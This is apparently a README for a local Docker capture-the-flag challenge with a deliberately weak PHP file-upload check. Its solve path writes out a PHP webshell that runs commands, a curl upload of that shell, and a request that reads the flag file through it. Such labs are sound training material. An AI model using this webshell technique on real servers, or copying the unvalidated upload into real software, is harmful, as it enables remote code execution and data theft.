# Egyptian Gate Upload (CTF)

Small file-upload themed CTF: run it locally with Docker, then exploit the loose upload validation to grab the flag.

## Hosting locally
- Prereqs: Docker + Docker Compose.
- Build and run: `docker compose up --build -d`
- App URL: http://localhost:5007/ (served by Apache in the container).
- Stop: `docker compose down`

## Challenge summary
- Upload endpoint at `/` saves any file (2 MB max) to `uploads/` with a random name and the original extension preserved.
- The flag lives at `/flag.txt`, outside the document root, so direct download like `/flag.txt` is blocked, but PHP can still read it.
- Apache executes `.php` files placed under the web root, and uploads are web-accessible.

## One straightforward solve path
1) Create a tiny PHP webshell that runs commands, e.g.:
   ```bash
   cat > shell.php <<'EOF'
   <?php
   $cmd = $_GET['cmd'] ?? 'id';
   system($cmd);
   EOF
   ```
2) Upload it with curl:
   ```
   curl -F "file=@shell.php" http://localhost:5007/
   ```
   The response JSON includes `file_url` like `uploads/64f1c3c7e9f24.php`.
3) Click the returned link or open it with a command parameter, e.g.:
   ```
   curl "http://localhost:5007/uploads/64f1c3c7e9f24.php?cmd=cat%20/flag.txt"
   ```
   Using the absolute path avoids directory guessing; the shell executes your command and prints the flag content.

## Resetting between runs
- Remove existing uploads: `rm -f uploads/*` (from the repo root) or recreate the container.
- Rebuild after code changes: `docker compose build --no-cache`.
